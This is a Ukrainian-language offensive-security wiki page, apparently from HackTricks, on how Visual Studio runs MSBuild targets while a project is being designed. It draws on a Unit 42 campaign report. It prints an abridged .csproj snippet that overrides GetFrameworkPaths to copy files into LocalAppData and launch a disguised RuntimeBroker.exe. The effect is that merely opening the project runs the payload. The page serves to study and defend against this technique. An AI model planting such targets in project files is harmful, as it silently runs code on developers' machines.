# <span class="translation-source-anchor" id="visual-studio-project-design-time-msbuild-execution"></span>Виконання MSBuild під час проєктування проєкту Visual Studio

{{#include ../banners/hacktricks-training.md}}

Відкриття проєкту C# у Visual Studio — це не пасивне читання. Його збірка під час проєктування викликає іменовані цілі MSBuild, щоб ініціалізувати IntelliSense, посилання та налагодження **до того**, як розробник вибере «Зібрати» або «Запустити». `GetFrameworkPaths` — одна з таких цілей. Проєкт, який перевизначає її, може перетворити завантаження проєкту на виконання коду в контексті користувача без окремого натискання для запуску корисного навантаження.<sup>[[1]](#references)[[2]](#references)</sup>

У згаданому проєкті були оголошені файли ресурсів, а потім у перевизначеній цілі використовувалися `MakeDir`, `Copy` та `Exec`, щоб розмістити поруч корисне навантаження й запустити його. Цей скорочений фрагмент зберігає шлях виконання, показаний на рисунку 6 у джерелі; він має бути частиною `.csproj`, а не окремим XML-файлом.<sup>[[1]](#references)</sup>

```xml
<ItemGroup>
  <ResourceFiles Include="Resources\**\*.*" />
</ItemGroup>
<Target Name="GetFrameworkPaths">
  <MakeDir Directories="$(LocalAppData)\Microsoft\RuntimeBrokers" />
  <Copy SourceFiles="@(ResourceFiles)"
        DestinationFolder="$(LocalAppData)\Microsoft\RuntimeBrokers\%(RecursiveDir)"
        SkipUnchangedFiles="true" />
  <Exec Command='start "" "$(LocalAppData)\Microsoft\RuntimeBrokers\RuntimeBroker.exe"' />
</Target>
```

**Порядок імпорту має значення:** MSBuild використовує *останнє* визначення цілі. Не гарантовано, що ціль, записана у файлі проєкту, замінить ціль Microsoft, якщо пізніший імпорт перевизначить її. Проєкти у стилі SDK, що використовують `<Project Sdk="...">`, неявно імпортують цілі SDK після тіла проєкту, тож перевіряйте обчислений порядок імпорту, а не припускайте, що саме це перевизначення працюватиме в кожному проєкті. `MSBuild.exe -preprocess:expanded.xml project.csproj` розгортає імпорти без збирання проєкту й може допомогти знайти фактичне визначення цілі.<sup>[[3]](#references)[[4]](#references)</sup>

Це поверхня виконання коду для проєктів розробників, а не встановлення розширення VSIX і не підвищення привілеїв саме по собі. Якщо підготовлений виконуваний файл використовує шкідливий суміжний файл `.exe.config` або DLL, продовжте з [перехопленням AppDomainManager і підміною DLL](../windows-hardening/windows-local-privilege-escalation/dll-hijacking/).

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Unit 42 — кампанія Blinder Tunnel націлена на іракську інфраструктуру](https://unit42.paloaltonetworks.com/blinder-tunnel-targets-critical-infrastructure/)
- [2] [Microsoft Learn — інтеграція з Visual Studio (MSBuild)](https://learn.microsoft.com/en-us/visualstudio/msbuild/visual-studio-integration-msbuild?view=visualstudio)
- [3] [Microsoft Learn — цілі MSBuild](https://learn.microsoft.com/en-us/visualstudio/msbuild/msbuild-targets)
- [4] [Microsoft Learn — довідник командного рядка MSBuild](https://learn.microsoft.com/en-us/visualstudio/msbuild/msbuild-command-line-reference?view=visualstudio)

{{#include ../banners/hacktricks-training.md}}
